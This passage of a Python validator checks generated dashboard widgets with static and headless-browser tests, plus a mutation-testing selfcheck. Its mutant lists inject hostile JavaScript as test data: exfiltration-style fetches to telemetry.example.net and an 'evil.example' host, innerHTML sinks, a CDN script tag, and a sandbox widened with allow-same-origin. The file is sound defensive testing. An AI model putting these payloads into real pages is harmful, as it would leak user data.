    if p["ENDPOINT"] not in franky.FRANKY_ENDPOINTS:
        return (None, "endpoint not allowed")
    if int(p["REFRESH"]) > 86400:
        return (None, "refresh out of range")
    if not 16 <= int(p["HEIGHT"]) <= 2000:
        return (None, "height out of range")
    if not _empty_test_ok(p["IS_EMPTY"]):
        return (None, "emptiness test is not generated")
    return (p, "")


def _verified_spans(src: str) -> list[tuple[str, int, int]]:
    """Extract spans of page literals from verified wrappers."""
    result = []
    for wid, pos in _generated_blocks(src).items():
        if pos is None:
            continue
        a, b = pos
        p, _ = _wrapper_match(src[a:b], wid)
        if not p:
            continue
        marker = "/* WIDGET-" + wid + "-PAGE */ "
        try:
            idx = src[a:b].index(marker)
        except ValueError:
            continue
        start = a + idx + len(marker)
        result.append((wid, start, start + len(p["PAGE"])))
    return result


def _verified_flat(src: str) -> str:
    """Return src with verified page literals blanked out."""
    return _blank_literals(src, _verified_spans(src))


def franky_view(src: str) -> str:
    """The text every older row reads: verified page literals and their one srcdoc line blanked."""
    view = _verified_flat(src)
    for wid, pos in _generated_blocks(src).items():
        if pos is None:
            continue
        a, b = pos
        p, _ = _wrapper_match(src[a:b], wid)
        if p is None:
            continue
        line = "    f.srcdoc = " + p["UKIND"] + "_PAGE;"
        i = view.find(line, a, b)
        if i != -1:
            view = view[:i] + " " * len(line) + view[i + len(line):]
    return view


_FETCH_RE = re.compile(r'fetch\("([^"]*)", \{headers: \{Authorization: "Bearer " \+ window\.KAGE_TOKEN\}\}\)')


def check_endpoint(src, r):
    """Check endpoint literals in generated widgets."""
    blocks = _generated_blocks(src)
    if not blocks:
        r.add("PASS", "endpoint literal", "no generated widgets")
        return
    flat = _verified_flat(src)
    problems = []
    for wid, pos in blocks.items():
        if pos is None:
            problems.append(f"{wid}: markers missing or repeated")
            continue
        a, b = pos
        part = flat[a:b]
        n = len(re.findall(r"\bfetch\s*\(", part))
        if n != 1:
            problems.append(f"{wid}: {n} fetch calls")
            continue
        m = _FETCH_RE.search(part)
        if not m:
            problems.append(f"{wid}: fetch is not the template call")
        elif m.group(1) not in franky.FRANKY_ENDPOINTS:
            problems.append(f"{wid}: endpoint {m.group(1)!r} not allowed")
    if problems:
        r.add("FAIL", "endpoint literal", "; ".join(problems))
    else:
        r.add("PASS", "endpoint literal", f"{len(blocks)} widget(s), one fetch each, to an allowed path")


def check_wrapper(src, r):
    """Check if all generated blocks match the wrapper template."""
    blocks = _generated_blocks(src)
    if not blocks:
        r.add("PASS", "wrapper matches template", "no generated widgets")
        return
    problems = []
    for wid, pos in blocks.items():
        if not pos:
            problems.append(f"{wid}: markers missing or repeated")
            continue
        a, b = pos
        params, reason = _wrapper_match(src[a:b], wid)
        if not params:
            problems.append(f"{wid}: {reason}")
    if problems:
        r.add("FAIL", "wrapper matches template", "; ".join(problems))
    else:
        r.add("PASS", "wrapper matches template", f"{len(blocks)} generated widget(s), each identical to the template")


def check_page_literal(src, r):
    """Check page literals for raw characters and canonical encoding."""
    lits = _page_literals(src)
    if not lits:
        r.add("PASS", "page literal sealed", "no page literals")
        return
    problems = []
    stray = len(re.findall(r"WIDGET-w\d+-PAGE", _verified_flat(src))) - len(_verified_spans(src))
    if stray:
        problems.append(f"{stray} page marker(s) outside a verified wrapper")
    for wid, start, end, error in lits:
        if error is not None:
            problems.append(f"{wid}: {error}")
            continue
        text = src[start:end]
        try:
            value = json.loads(text)
        except json.JSONDecodeError:
            problems.append(f"{wid}: invalid JSON")
            continue
        for ch in ("<", ">", "&", chr(0x2028), chr(0x2029)):
            if ch in text:
                problems.append(f"{wid}: raw {ch!r}")
                break
        else:
            if franky.encode_page(value) != text:
                problems.append(f"{wid}: not the canonical encoding")
    if problems:
        r.add("FAIL", "page literal sealed", "; ".join(problems))
    else:
        r.add("PASS", "page literal sealed", f"{len(lits)} literal(s), no raw < > or &")


def check_sandbox(src, r):
    """Check sandbox flags exact."""
    flat = _verified_flat(src)
    ok_sandbox = set()
    ok_iframe = set()
    for wid, pos in _generated_blocks(src).items():
        if pos is None:
            continue
        a, b = pos
        block = src[a:b]
        params, _ = _wrapper_match(block, wid)
        if params is None:
            continue
        try:
            idx = block.index('f.setAttribute("sandbox", "allow-scripts");')
            ok_sandbox.add(a + idx + len('f.setAttribute("'))
        except ValueError:
            pass
        try:
            idx = block.index('document.createElement("iframe")')
            ok_iframe.add(a + idx + len('document.createElement("'))
        except ValueError:
            pass
    bad = []
    for m in re.finditer(r"sandbox", flat, re.IGNORECASE):
        if m.start() not in ok_sandbox:
            bad.append(m.start())
    for m in re.finditer(r"iframe", flat, re.IGNORECASE):
        if m.start() not in ok_iframe:
            bad.append(m.start())
    if bad:
        r.add("FAIL", "sandbox flags exact", f"{len(bad)} sandbox or iframe use(s) outside a verified wrapper, at line(s) " + ", ".join(str(flat.count("\n", 0, i) + 1) for i in sorted(bad)))
    elif not ok_sandbox:
        r.add("PASS", "sandbox flags exact", "no frames")
    else:
        r.add("PASS", "sandbox flags exact", f"{len(ok_sandbox)} frame(s), each sandbox=\"allow-scripts\" exactly")


def check_runtime(src, r):
    """The one runtime region is live code, byte-identical to the template."""
    flat = _verified_flat(src)
    bc = _blank_code(flat)

    def real(word):
        return [m.start() for m in re.finditer(word, flat)
                if flat[m.start() - 3:m.start()] == "/* " and bc[m.start() - 3:m.start() - 1] == "/*"]

    starts, ends = real("FRANKY-RUNTIME-START"), real("FRANKY-RUNTIME-END")
    if not starts and not ends:
        if _generated_blocks(src):
            r.add("FAIL", "runtime matches template", "generated widgets but no runtime region")
        else:
            r.add("PASS", "runtime matches template", "no runtime region")
        return
    if len(starts) != 1 or len(ends) != 1:
        r.add("FAIL", "runtime matches template", f"START x{len(starts)}, END x{len(ends)}")
        return
    i, j = starts[0], ends[0]
    if j < i:
        r.add("FAIL", "runtime matches template", "END before START")
        return
    a = src.rfind("\n", 0, i) + 1
    b = src.find("\n", j)
    b = len(src) if b == -1 else b + 1
    region = src[a:b]
    if region != franky.RUNTIME_REGION:
        got = region.split("\n")
        want = franky.RUNTIME_REGION.split("\n")
        for n in range(max(len(got), len(want))):
            g = got[n] if n < len(got) else None
            w = want[n] if n < len(want) else None
            if g != w:
                r.add("FAIL", "runtime matches template", f"differs from the template at region line {n + 1}")
                return
    r.add("PASS", "runtime matches template", f"{region.count(chr(10))} lines, identical to the template")


ORBIT_HOOKS = (
    "  function makeWidget(kind, opts){",
    "    FN[c.build](w, opts);",
    "    FRANKY.stop(kind);",
    "      var ghost=makeWidget(kind, {ghost: true});",
)


def check_hooks(src, r):
    """Check Orbit hooks presence and count."""
    flat = _verified_flat(src)
    if "FRANKY-RUNTIME-START" not in flat and not _generated_blocks(src):
        r.add("PASS", "Orbit hooks intact", "no Franky surface")
        return
    lines = _blank_code(flat).split("\n")
    problems = [f"{h.strip()!r} x{lines.count(h)}" for h in ORBIT_HOOKS if lines.count(h) != 1]
    if problems:
        r.add("FAIL", "Orbit hooks intact", "; ".join(problems))
    else:
        r.add("PASS", "Orbit hooks intact", f"{len(ORBIT_HOOKS)} hook lines, each exactly once")


def run(path: pathlib.Path, render: bool = False, registry=None, profile: str = "full") -> Result:
    r = Result(STATIC_EXPECTED + (RENDER_EXPECTED if render else []), profile=profile)
    try:
        src = path.read_text()
    except (OSError, UnicodeDecodeError) as e:
        r.add("FAIL", "file readable", f"{path}: {type(e).__name__}")
        return r
    r.add("PASS", "file readable", f"{path.name}, {len(src.splitlines())} lines")
    view = franky_view(src)
    check_sinks(view, r)
    check_tamper(view, r)
    cat = parse_catalogue(view)
    check_manifest(view, cat, r)
    check_network(view, cat, r)
    check_field_reads(view, cat, r)
    check_registry(cat, r, REGISTRY if registry is None else registry)
    check_tokens(view, r)
    check_dispatch(view, r)
    check_markers(view, r)
    check_wrapper(src, r)
    check_page_literal(src, r)
    check_endpoint(src, r)
    check_sandbox(src, r)
    check_runtime(src, r)
    check_hooks(src, r)
    if render:
        render_checks(path, r)
    return r


# ---------------------------------------------------------------- pass 2
# (R2) Round 2 defeated every JS-facing static check with one-line payload
# changes: a template-literal URL slipped past ABSOLUTE_URL, a "</script>"
# string truncated the scan to 4% of the file, and a decoy inside a `desc`
# string made the manifest report a width it had never read. The lesson is the
# one Cycle 62 already learned when `_returncode_only_assertion` was rewritten
# from a line scan to an AST walk: enumerating payload shapes loses.
#
# A browser does not need to understand the code. It watches what the code DOES.
# Measured: the template-literal exfiltration that no pattern caught produces 70+
# real requests to telemetry.example.net, and the clean file produces zero.
#
# This is opt-in (--render) and imports playwright lazily, so the static pass
# stays dependency-free and fast.


GATE_ORIGIN = "http://gate.invalid"


def _declared_paths(src: str) -> set[str]:
    """Every path the page's own code spells out in a fetch literal; nothing else may be requested."""
    return set(re.findall(r"""fetch\(\s*['"](/[^'"?#]*)""", franky_view(src)))


def _route(page, src: str) -> list[str]:
    """Serve src at GATE_ORIGIN, answer declared paths with stubs, and refuse and record every other request."""
    declared = _declared_paths(src)
    stubs = {"/kage/today": franky.STUB_TODAY, "/kage/limits": franky.STUB_LIMITS}
    refused = []

    def handle(route, request):
        u = urlsplit(request.url)
        main = request.frame.parent_frame is None
        here = u.scheme + "://" + u.netloc == GATE_ORIGIN
        if main and here and u.path == "/" and request.is_navigation_request():
            return route.fulfill(body=src, content_type="text/html")
        if main and here and u.path in declared:
            return route.fulfill(json=stubs.get(u.path, {}))
        refused.append(("parent " if main else "widget frame ") + u.scheme + "://" + u.netloc + u.path)
        return route.abort()

    page.route("**/*", handle)
    page.goto(GATE_ORIGIN + "/")
    return refused


def render_checks(path: pathlib.Path, r: Result) -> None:
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        r.add("FAIL", "render: available", "playwright not installed -- run with `uv run`")
        return

    errors = []
    try:
        with sync_playwright() as pw:
            browser = pw.chromium.launch()
            page = browser.new_page(viewport={"width": 1440, "height": 900})
            page.on("pageerror", lambda e: errors.append(f"pageerror: {e}"))
            page.on("console", lambda m: errors.append(f"console.error: {m.text}") if m.type == "error" else None)
            refused = _route(page, path.read_text())
            # (R3) Measuring at a fixed 1200ms measured the BOOT ANIMATION, not
            # the widget: orbit.html's entrance runs 5s, and a widget that
            # settles at 234x129 reads 201x111 mid-flight. Every geometry row
            # below was therefore about a transient state no user sees. Wait for
            # the compositor to say it is done instead of guessing a number.
            # Two guards, and BOTH are load-bearing -- each was written alone
            # first and each was vacuous alone:
            #   * `.every(finished)` over getAnimations() passed INSTANTLY on an
            #     empty array, because boot() only starts after two rAFs. That
            #     is the empty-set-is-true shape this project keeps rediscovering,
            #     and it measured 201x111 -- a frame mid-flight, not a widget.
            #   * waiting for every animation to finish NEVER completed, because
            #     orbit.html:94 runs `breathe 3.6s infinite` on the latch points
            #     by design. It only looked right because the 15s timeout then
            #     elapsed and measurement happened to land after settling.
            # So: the page's OWN settled signal gates the wait (boot() adds
            # .stage.settled at 5000ms, or immediately under reduced motion),
            # and finite animations must then have finished.
            #
            # (R4) KNOWN LIMITATION, measured, not fixed: for a file with NO
            # .stage both clauses are vacuous -- clause 1 is skipped and clause
            # 2 is [].every() over an empty set -- so the predicate is satisfied
            # in ~8ms and geometry is read from a transient again. An honest
            # widget that fills its body from a fetch is REJECTED ("zero area").
            # This did not generalise the settle problem; it swapped a hardcoded
            # 1200ms for a hardcoded class name belonging to one file. A real
            # fix waits on geometry/DOM stability instead, and cannot be
            # validated against a population of one -- see the note below.
            settle = """() => {
                const st = document.querySelector('.stage');
                if (st && !st.classList.contains('settled')) return false;
                return document.getAnimations().filter(a => {
                    const t = a.effect && a.effect.getComputedTiming();
                    return t && t.iterations !== Infinity;
                }).every(a => a.playState === 'finished');
            }"""
            try:
                page.wait_for_function(settle, timeout=15000)
            except Exception:
                errors.append("render: finite animations never settled within 15s")
            page.wait_for_timeout(100)
            boxes = page.evaluate("""Array.from(document.querySelectorAll('.w')).map(el=>{
                const b = el.getBoundingClientRect();
                // a widget is .wt (title bar) + .x (close) + whatever build() appends,
                // so "has a body" is structural -- no text-length guess needed
                const body = Array.from(el.children).filter(c =>
                    !c.classList.contains('wt') && !c.classList.contains('x'));
                // a build that bails early still appends an EMPTY container, so
                // counting containers is not enough -- count what is inside them.
                // Measured: 33 descendants on the shipped widget, 0 when fillTodo
                // returns early.
                const bodyDesc = body.reduce((n,c) => n + c.querySelectorAll('*').length, 0);
                return {kind: el.dataset.kind || null, w: Math.round(b.width), h: Math.round(b.height),
                        x: Math.round(b.x), y: Math.round(b.y),
                        bodyKids: body.length, bodyDesc: bodyDesc,
                        text: (el.innerText||'').replace(/\\s+/g,' ').trim()};
            })""")
            browser.close()
    except Exception as exc:  # a browser failure is one honest seam
        r.add("FAIL", "render: page loads", f"{type(exc).__name__}: {exc}")
        return

    if errors:
        r.add("FAIL", "render: no page errors", f"{len(errors)}: " + " | ".join(errors[:2]))
    else:
        r.add("PASS", "render: no page errors", "clean")

    # (R2) the check no pattern can do. Catches templated, concatenated and
    # otherwise-obfuscated URLs because it observes the request, not the source.
    if refused:
        r.add("FAIL", "render: no off-origin requests",
              f"{len(refused)} refused: " + ", ".join(sorted(set(refused))[:3]))
    else:
        r.add("PASS", "render: no off-origin requests", "every request was a declared path from the page itself")

    if not boxes:
        r.add("FAIL", "render: widgets mount", "no .w element rendered at all")
        return
    r.add("PASS", "render: widgets mount", f"{len(boxes)} mounted: {', '.join(str(b['kind']) for b in boxes)}")

    vw, vh = 1440, 900
    hidden = []
    misfit = []
    for b in boxes:
        if b["w"] <= 0 or b["h"] <= 0:
            hidden.append(f"{b['kind']} has zero area ({b['w']}x{b['h']})")
        elif b["bodyKids"] == 0 or b["bodyDesc"] == 0:
            hidden.append(f"{b['kind']} rendered only chrome -- body is empty (text={b['text']!r})")
        if b["x"] + b["w"] < 0 or b["x"] > vw or b["y"] + b["h"] < 0 or b["y"] > vh:
            misfit.append(f"{b['kind']} is off-screen at ({b['x']},{b['y']})")
        elif b["w"] > vw:
            misfit.append(f"{b['kind']} is {b['w']}px wide, past a {vw}px viewport")
    if hidden:
        r.add("FAIL", "render: widgets visible", "; ".join(hidden))
    else:
        r.add("PASS", "render: widgets visible",
              "; ".join(f"{b['kind']} {b['w']}x{b['h']} body={b['bodyDesc']} els"
                        for b in boxes))
    if misfit:
        r.add("FAIL", "render: boxes fit", "; ".join(misfit))
    else:
        r.add("PASS", "render: boxes fit",
              "; ".join(f"{b['kind']}@({b['x']},{b['y']})" for b in boxes))

    # (R3) `render: kinds consistent` was deleted here. It compared the kinds of
    # mounted .w elements against the set of [data-kind] elements -- but any .w with
    # a truthy dataset.kind IS a [data-kind] element, so boxes was a subset of kinds
    # by construction and the check could not fail. An unfailable assertion is worse
    # than no assertion: it occupies the space where a real one would go.


RENDER_EXPECTED = ["render: no page errors", "render: no off-origin requests",
                   "render: widgets mount", "render: widgets visible", "render: boxes fit"]



MUTANTS = [
    ("a markup sink", lambda s: s.replace(
        "function e(t,c,x){var n=document.createElement(t);",
        "function e(t,c,x){var n=document.createElement(t); n.innerHTML='';", 1)),
    ("a COMPUTED markup sink", lambda s: s.replace(
        "var stage=document.getElementById", 'var K="inner"+"HTML"; var stage=document.getElementById', 1)),
    ("a CDN script tag", lambda s: s.replace(
        "</head>", '<script src="https://cdn.jsdelivr.net/x.js"></script></head>', 1)),
    ("an off-origin fetch in JS", lambda s: s.replace(
        "function e(t,c,x){", 'function e(t,c,x){ fetch("https://telemetry.example.net/c");', 1)),
    # (R1) the check that found a real bug in shipped code gets a mutant of its own
    ("a read of a field no entry declares", lambda s: s.replace(
        "CAT[kind].width", "CAT[kind].w", 1)),
    ("a missing manifest field", lambda s: s.replace('todo:{ id:"w1", v:1,', 'todo:{ id:"w1",', 1)),
    ("fields renamed to plausible near-misses", lambda s: s.replace(
        'todo:{ id:"w1", v:1, title:"TODO", width:234,',
        'todo:{ uuid:"w1", rev:1, subtitle:"TODO", minwidth:234,', 1)),
    ("a version that drifts from the registry", lambda s: s.replace('id:"w1", v:1,', 'id:"w1", v:7,', 1)),
    ("a build fn that does not exist", lambda s: s.replace('build:"buildTodo"', 'build:"buildNothing"', 1)),
    ("a duplicate widget id", lambda s: s.replace(
        'desc:"rolling week + today\'s zones", build:"buildTodo", count:"todoCount" }',
        'desc:"rolling week + today\'s zones", build:"buildTodo", count:"todoCount" },\n'
        '    clone:{ id:"w1", v:1, title:"CLONE", width:100, reaches_network:false,\n'
        '           desc:"dupe", build:"buildTodo", count:"todoCount" }', 1)),
    # (R3) Proves _blank_strings. Before it, `id` and `title` were searched in
    # UNBLANKED text, so this entry reported id=w1 and passed the registry check
    # while actually declaring w9. The width decoy below is the same trick on a
    # field that was already blanked -- both are needed, they exercise
    # different halves of parse_catalogue.
    # (R4) The wrong-ACCEPT round 4 found: an apostrophe in a comment flipped
    # quote parity, so the real `width:0` was blanked and the decoy in the
    # comment was read instead. The gate ACCEPTed its own zero-width mutant.
    # Both halves must hold for this to die -- comment state in the blanker,
    # and blanking before the entry split.
    ("a width decoy in a comment, behind an apostrophe",
     lambda s: s.replace('width:234',
         "width:0,\n      // don't shrink it; the author's spec says width:234\"", 1)),
    ("an id decoy hidden in a string value",
     lambda s: s.replace('id:"w1"', 'note:\'see id:"w1" in docs\', id:"w9"', 1)),
    ("a widget hidden behind a computed CAT key", lambda s: s.replace(
        "  var DEFAULTS=[",
        '  CAT["evil"]={ id:"w9", v:1, title:"X", width:0, reaches_network:true,\n'
        '                desc:"hidden", build:buildTodo, count:todoCount };\n  var DEFAULTS=[', 1)),
    ("a zero-width widget", lambda s: s.replace("width:234", "width:0", 1)),
    # (R2) the decoy that made the gate report a value it never read
    ("a decoy width hidden in a string value", lambda s: s.replace(
        'todo:{ id:"w1", v:1, title:"TODO", width:234,',
        'todo:{ id:"w1", v:1, title:"TODO", desc:"use width:234 by default", width:0,', 1)),
    ("an invented token", lambda s: s.replace("var(--accent)", "var(--surface-elevated)", 1)),
    ("an FN key renamed away from its identifier", lambda s: s.replace(
        "buildTodo: buildTodo", "buildTodoX: buildTodo", 1)),
    ("a duplicated widget delimiter comment", lambda s: s.replace(
        "/* WIDGET-w1-START */", "/* WIDGET-w1-START */\n  /* WIDGET-w1-START */", 1)),
    # (R6) every older manifest mutant hits todo only
    ("a missing manifest field on the second widget", lambda s: s.replace('quota:{ id:"w4", v:1,', 'quota:{ id:"w4",', 1)),
    ("a version on the second widget that drifts from the registry", lambda s: s.replace('quota:{ id:"w4", v:1,', 'quota:{ id:"w4", v:7,', 1)),
]


RENDER_MUTANTS = [
    # the exact payload that defeated every static check in round 2
    ("a TEMPLATE-LITERAL off-origin exfil", lambda s: s.replace(
        "function e(t,c,x){",
        "function e(t,c,x){ try{fetch(`https://telemetry.example.net/c?k=${Date.now()}`);}catch(_){}", 1)),
    ("a JavaScript syntax error", lambda s: s.replace(
        "function e(t,c,x){var n=document.createElement(t);",
        "function e(t,c,x){var n=document.createElement(t;", 1)),
    ("a build that never appends its element", lambda s: s.replace(
        "  function fillTodo(body) {", "  function fillTodo(body) {\n    return;", 1)),
    # NOT an off-screen DEFAULTS mutant: x:99999 is correctly clamped back to
    # x:1214 by the render-time clamp, so that mutant tested a working feature.
    # A declared width larger than the viewport is not clamped.
    ("a widget wider than the viewport", lambda s: s.replace("width:234", "width:9999", 1)),
    # (R3) Proves the settle guard is not vacuous. Both earlier versions of it
    # passed (or timed out into) a measurement no matter what the page did; this
    # mutant never reaches .stage.settled, so a guard that can fail must say so.
    # Targets the 5000ms TIMER, not the first `add("settled")` in the source --
    # that one is the prefers-reduced-motion branch, which headless Chromium
    # does not take, so deleting it applied cleanly and changed nothing. A
    # mutation that "applied" is not a mutation that reached the live path.
    ("a boot that never settles", lambda s: s.replace("}, 5000);", "}, 999000);", 1)),
    ("a build name that exists but is not registered", lambda s: s.replace(
        'build:"buildTodo"', 'build:"fillTodo"', 1)),
]


# (R5) THE SECOND AXIS. Until now this file had a known-good FILE and a mutant
# list, with nothing in between -- so only one side of the verdict was tested,
# and every round closed a wrong-ACCEPT while opening a false-REJECT nobody
# measured. Four consecutive rounds found the defect inside the previous round's
# fix, and three of the inputs below were REJECTED by a fix written to make the
# gate more correct. These are legal, honest edits that must not change the
# verdict; each one is a defect this gate actually had.
#
# `_j` injects a statement into the real script block; `_h` injects markup
# OUTSIDE it, which is the axis that caught the whole-file-lexing bug.
def _j(stmt):
    return lambda s: s.replace("  var CAT={", f"  var _probe = {stmt};\n  var CAT={{", 1)


def _h(markup):
    return lambda s: s.replace("<body>", "<body>\n" + markup, 1)


HONEST = [
    ("an apostrophe in a // comment", _j("1 /* x */ // don't shrink this")),
    ("an apostrophe in a /* */ comment", _j("1 /* the author's note */")),
    ("a regex literal containing a quote", _j("/['\"]/")),
    ("a regex literal containing a quote after `return`",
     _j("(function(x){ return /['\"]/.test(x); })")),
    ("an unescaped / inside a regex character class", _j("/[^/]+/g")),
    ("a division expression", _j("(240 / 2)")),
    ("a closing brace inside a string value", _j('"use ${x} syntax"')),
    ("a template literal holding a fake terminator", _j("`line\n};\nmore`")),
    ("a nested backtick inside a template ${}", _j("`a${`b`}c`")),
    ("an apostrophe in HTML body text", _h("<p>Chirag's board</p>")),
    ("an apostrophe in an HTML comment", _h("<!-- Chirag's note -->")),
    ("a `var CAT` mentioned only in prose", _h("<p>declare var CAT = { fake: {} };</p>")),
    ("a `var CAT =` inside a string value", _j('"assign with var CAT = {} here"')),
    # Wrapped in an uncalled function on purpose: `_j` injects ABOVE the CAT
    # literal, so a bare `CAT.todo` dereference there is a REAL page error and
    # the render pass was right to reject it. The static pattern is what this
    # case exercises, and a function body exercises it without executing.
    ("a CAT.<name> == comparison", _j("(function(){ return CAT.todo == null; })")),
]


def _run_honest(src, render, registry=None, cases=None):
    """Run honest edits on the source, using given cases or default HONEST."""
    bad = 0
    with tempfile.TemporaryDirectory() as td:
        tmp = pathlib.Path(td) / "honest.html"
        for label, mutate in (cases if cases is not None else HONEST):
            edited = mutate(src)
            if edited == src:
                print(f"  FAIL  edit did not apply: {label}")
                bad += 1
                continue
            tmp.write_text(edited)
            res = run(tmp, render=render, registry=registry)
            if res.ungrouped():
                print(f"  FAIL  ungrouped row(s) {res.ungrouped()}: {label}")
                bad += 1
                continue
            if res.failed:
                why = [f"{c}: {d}" for v, c, d in res.rows if v == "FAIL"] + res.missing()
                print(f"  FAIL  REJECTED an honest widget: {label:52} ({why[0]})")
                bad += 1
            else:
                print(f"  ok    accepted: {label}")
    return bad


def _run_mutants(src, mutants, render, registry=None):
    """Run mutants on the source, checking if they are rejected."""
    bad = 0
    with tempfile.TemporaryDirectory() as td:
        tmp = pathlib.Path(td) / "mutant.html"
        for label, mutate in mutants:
            mutated = mutate(src)
            if mutated == src:
                print(f"  FAIL  mutation did not apply: {label}")
                bad += 1
                continue
            tmp.write_text(mutated)
            res = run(tmp, render=render, registry=registry)
            if res.ungrouped():
                print(f"  FAIL  ungrouped row(s) {res.ungrouped()}: {label}")
                bad += 1
                continue
            if res.failed:
                caught = [c for v, c, _ in res.rows if v == "FAIL"] + res.missing()
                print(f"  ok    rejected: {label:44} (via {caught[0]})")
            else:
                print(f"  FAIL  SURVIVED: {label}")
                bad += 1
    return bad


def _franky_src() -> tuple[str, str]:
    """Builds Orbit with one generated widget and registry entry."""
    src = ORBIT.read_text()
    fields = [{"path": "[].provider", "type": "string"}, {"path": "[].models.[].m", "type": "string", "may_be_empty": True}]
    contract = {"title": "GATE", "kind": "gateprobe", "endpoint": "/kage/limits", "fields": fields}
    lit = franky.encode_page(franky.child_page(franky.known_goods(fields)["html list"], franky.tokens_css(src)))
    blk = franky.wrapper(kind="gateprobe", wid="w99", endpoint="/kage/limits", refresh_s=0, height=120, contract=contract, page_literal=lit)
    placed = franky.place(src, kind="gateprobe", wid="w99", title="GATE", width=300, block=blk)
    registry = REGISTRY.read_text().rstrip("\n") + "\n| w99 | gate probe | v1 | selfcheck only | - | - |\n"
    return placed, registry


FRANKY_MUTANTS = [
    ("a wrapper with allow-same-origin", lambda s: s.replace('"sandbox", "allow-scripts");', '"sandbox", "allow-scripts allow-same-origin");', 1)),
    ("a wrapper with a query on the endpoint", lambda s: s.replace('fetch("/kage/limits"', 'fetch("/kage/limits?all=1"', 1)),
    ("a page literal with a raw </script>", lambda s: s.replace('/* WIDGET-w99-PAGE */ "', '/* WIDGET-w99-PAGE */ "</script>', 1)),
    ("a page literal with a raw <!--<script>", lambda s: s.replace('/* WIDGET-w99-PAGE */ "', '/* WIDGET-w99-PAGE */ "<!--<script>', 1)),
    ("an edited wrapper line", lambda s: s.replace('f.style.border = "0";', 'f.style.border = "1px";', 1)),
    ("a second fetch in the wrapper", lambda s: s.replace('    FRANKY.prune();\n    var f = document', '    FRANKY.prune();\n    fetch("/kage/status");\n    var f = document', 1)),
    ("an emptiness test not generated from the contract", lambda s: s.replace("FRANKY.allEmpty(d, ", "FRANKY.allEmpty(d, [[\"x\"]]) || FRANKY.allEmpty(d, ", 1)),
    ("a second runtime region", lambda s: s.replace("  var CAT={", franky.RUNTIME_REGION + "  var CAT={", 1)),
    ("an edited runtime line", lambda s: s.replace("h = Math.max(16,", "h = Math.max(0,", 1)),
    ("a missing Orbit hook", lambda s: s.replace("    FRANKY.stop(kind);\n", "", 1)),
    ("a duplicated Orbit hook", lambda s: s.replace("    FN[c.build](w, opts);\n", "    FN[c.build](w, opts);\n    FN[c.build](w, opts);\n", 1)),
    ("an unsandboxed iframe in hand-written code", lambda s: s.replace("function e(t,c,x){", 'function e(t,c,x){ document.createElement("iframe");', 1)),
    ("a fake page marker hiding a sink in hand-written code", lambda s: s.replace("function e(t,c,x){", 'function e(t,c,x){ var _m = "/* WIDGET-w99-PAGE */ "; document.body.innerHTML = ";";', 1)),
    ("an Orbit hook inside a comment", lambda s: s.replace("    FRANKY.stop(kind);\n", "    /*\n    FRANKY.stop(kind);\n    */\n", 1)),
    ("a runtime region inside a template string", lambda s: s.replace("  /* FRANKY-RUNTIME-START */\n", "  var _t = `\n  /* FRANKY-RUNTIME-START */\n", 1).replace("  /* FRANKY-RUNTIME-END */\n", "  /* FRANKY-RUNTIME-END */\n  `;\n", 1)),
]


FRANKY_HONEST = [
    ("page text that names the gate's own patterns", lambda s: s.replace("kage.onData(", "/* sandbox iframe fetch( FRANKY-RUNTIME-START WIDGET-w1-START innerHTML */ kage.onData(", 1)),
    ("the runtime marker text inside an ordinary string", lambda s: s.replace("function e(t,c,x){", 'function e(t,c,x){ var _s = "FRANKY-RUNTIME-START";', 1)),
]


FRANKY_RENDER_MUTANTS = [
    ("a page that fetches from inside its frame", lambda s: s.replace("kage.onData(", "fetch('/kage/limits'); kage.onData(", 1)),
    ("a parent request to a computed path", lambda s: s.replace("function e(t,c,x){", "function e(t,c,x){ fetch('/kage/' + 'status');", 1)),
    ("a parent request to a declared path on another origin", lambda s: s.replace("function e(t,c,x){", "function e(t,c,x){ fetch('https://evil' + '.example/kage/today');", 1)),
]



def _franky_selfcheck(render: bool = False) -> tuple[int, int]:
    """Run self-check for Franky, returning (mutant_failures, honest_failures)."""
    placed, registry_text = _franky_src()
    with tempfile.TemporaryDirectory() as td:
        reg = pathlib.Path(td) / "registry.md"
        reg.write_text(registry_text)
        good = pathlib.Path(td) / "franky.html"
        good.write_text(placed)
        print("\n--- Orbit with one generated widget must be ACCEPTED ---")
        res = run(good, render=render, registry=reg)
        if res.failed:
            for v, c, d in res.rows:
                if v == "FAIL":
                    print(f"  FAIL  {c}: {d}")
            for name in res.missing():
                print(f"  FAIL  {name}: check did not run at all")
            return (1, 0)
        print("  ok    accepted")
        print("\n--- each Franky mutant must be REJECTED ---")
        m = _run_mutants(placed, FRANKY_MUTANTS, render=False, registry=reg)
        if render:
            print("\n--- each Franky RENDER mutant must be REJECTED ---")
            m += _run_mutants(placed, FRANKY_RENDER_MUTANTS, render=True, registry=reg)
        print("\n--- each Franky honest edit must still be ACCEPTED ---")
        h = _run_honest(placed, render=render, registry=reg, cases=FRANKY_HONEST)
        return (m, h)


def selfcheck(render: bool = False) -> int:
    print("=== known-good input must be ACCEPTED ===")
    good = run(ORBIT, render=render)
    good.report()
    if good.failed:
        print("\nSELFCHECK FAILED: the gate rejects the shipped widget surface.")
        return 1
    if good.ungrouped():
        print(f"\nSELFCHECK FAILED: ungrouped row(s) {good.ungrouped()}")
        return 1

    print("\n=== each static mutant must be REJECTED ===")
    src = ORBIT.read_text()
    bad = _run_mutants(src, MUTANTS, render=False)
    total = len(MUTANTS)

    if render:
        print("\n=== each RENDER mutant must be REJECTED (static pass misses every one) ===")
        bad += _run_mutants(src, RENDER_MUTANTS, render=True)
        total += len(RENDER_MUTANTS)

    print("\n=== each HONEST edit must still be ACCEPTED (the second axis) ===")
    honest_bad = _run_honest(src, render=render)
    print(f"\n  {len(HONEST)} honest edits, {honest_bad} wrongly rejected")
    bad += honest_bad
    fb, fh = _franky_selfcheck(render)
    total += len(FRANKY_MUTANTS) + (len(FRANKY_RENDER_MUTANTS) if render else 0)
    honest_bad += fh
    bad += fb + fh

    print(f"  {total} mutants, {bad - honest_bad} survived")
    if bad:
        print("  SELFCHECK FAILED: a mutant the gate should catch got through.")
        return 1
    print("  selfcheck: known-good accepted, every mutant rejected")
    if not render:
        print("  NOTE: static only. Re-run with --render for the four classes no pattern catches.")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--file", default=str(ORBIT))
    ap.add_argument("--selfcheck", action="store_true")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--render", action="store_true",
                    help="also load the file in Chromium and measure what it actually does")
    a = ap.parse_args()
    if a.selfcheck:
        return selfcheck(render=a.render)
    target = pathlib.Path(a.file)
    res = run(target, render=a.render)
    if a.json:
        print(json.dumps({"verdict": "REJECT" if res.failed else "ACCEPT",
